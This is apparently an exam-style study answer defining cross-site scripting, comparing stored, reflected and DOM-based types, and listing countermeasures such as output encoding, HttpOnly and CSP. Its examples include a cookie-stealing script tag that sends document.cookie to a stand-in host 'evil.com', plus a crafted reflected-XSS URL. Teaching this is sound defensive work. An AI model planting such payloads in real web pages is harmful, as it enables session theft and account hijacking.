# PYQ 4: What Is Cross-Site Scripting (XSS)? Explain Different Types of XSS

**Module**: Module 4 (Software Vulnerabilities, Email Security & Malware)  
**Asked in University Exams**:
- **April 2023 — Q.7 (a) [7 Marks]**: *What is XSS and explain different types of XSS?*
- **April 2019 — Q.8 (i) [7 Marks]**: *Define the following attack in detail: Cross site scripting (XSS).*

---

## Complete Exam Answer

### 1. Definition of Cross-Site Scripting (XSS)
> **Cross-Site Scripting (XSS)** is a client-side web security vulnerability in which an attacker injects **malicious executable scripts (usually JavaScript)** into pages served by a trusted web application.
> - When a victim visits the page, the victim's browser executes the injected script within the security context of the trusted website, allowing the attacker to **steal session cookies (`document.cookie`)**, hijack accounts, log keystrokes, or modify page content.

---

### 2. Block Diagram of an XSS Attack

```
+--------------+    1. Injects Malicious Script:             +--------------------+
|   ATTACKER   |    `<script>send(document.cookie)</script>` | VULNERABLE WEBSITE |
+--------------+ ------------------------------------------> | (Fails to Escape   |
       ^                                                     |  User HTML Input)  |
       |                                                     +--------------------+
       | 3. Victim's Browser Executes Script &                         |
       |    Sends Session Cookie to Attacker!                          | 2. Serves HTML Page
       |                                                               |    Containing Script
       |                                                               v
       |                                                     +--------------------+
       +---------------------------------------------------- |  VICTIM'S BROWSER  |
                  Attacker Hijacks Victim's Account!         +--------------------+
```

---

### 3. Different Types of XSS (The 3 Categories)

#### 1. Stored XSS (Persistent XSS)
- **Definition**: The malicious script injected by the attacker is **permanently stored** on the target server (inside a database, comment field, forum post, or user profile).
- **How It Works**:
  1. Attacker submits a comment containing `<script>fetch('http://evil.com?c='+document.cookie)</script>`.
  2. The server stores this raw string in its database.
  3. **Every visitor** who views that page receives the malicious script from the server, and their browser executes it automatically.
- **Severity**: **Most dangerous** type of XSS because it infects all visitors without requiring them to click a special link.

---

#### 2. Reflected XSS (Non-Persistent XSS)
- **Definition**: The malicious script is **not stored** in the database; instead, it is placed inside a **crafted URL or HTTP request parameter** and immediately **reflected back** in the server's HTTP response (such as a search results page or error page).
- **How It Works**:
  1. Attacker sends a phishing link to the victim:
     `http://bank.com/search?q=<script>stealCookie()</script>`
  2. When the victim clicks the link, the server responds with `Results for: <script>stealCookie()</script>`, and the victim's browser runs the script.

---

#### 3. DOM-Based XSS (Document Object Model XSS)
- **Definition**: The vulnerability exists **entirely in the client-side JavaScript code** rather than the server-side code.
- **How It Works**:
  1. Client-side JavaScript reads untrusted data from the URL (such as `window.location.hash` or `document.URL`) and writes it unsafely into the page's DOM using `innerHTML` or `document.write()`.
  2. The malicious payload is executed locally inside the browser without ever being processed by the server.

---

### 4. Comparison Table of the 3 Types of XSS

| Feature | Stored XSS | Reflected XSS | DOM-Based XSS |
| :--- | :--- | :--- | :--- |
| **Persistence** | **Persistent** (Saved in Server DB) | **Non-Persistent** (In URL/Request) | **Non-Persistent** (In Client DOM) |
| **Where Flaw Lies** | Server-side rendering from DB | Server-side echoing of input | Client-side JavaScript (`innerHTML`) |
| **Victim Interaction** | Just browsing the infected page | Clicking a crafted malicious link | Clicking a crafted malicious link |
| **Common Target** | Comments, forum posts, profiles | Search bars, error messages | Single-Page Apps (`location.hash`) |

---

### 5. Prevention / Countermeasures Against XSS
1. **Context-Aware Output Encoding**: Escape `<`, `>`, `"`, `'`, and `&` into HTML entities (`&lt;`, `&gt;`, `&quot;`) before rendering user input.
2. **`HttpOnly` Cookie Flag**: Prevents JavaScript (`document.cookie`) from accessing session cookies.
3. **Content Security Policy (CSP)**: Restricts where scripts can be loaded from and blocks unauthorized inline scripts.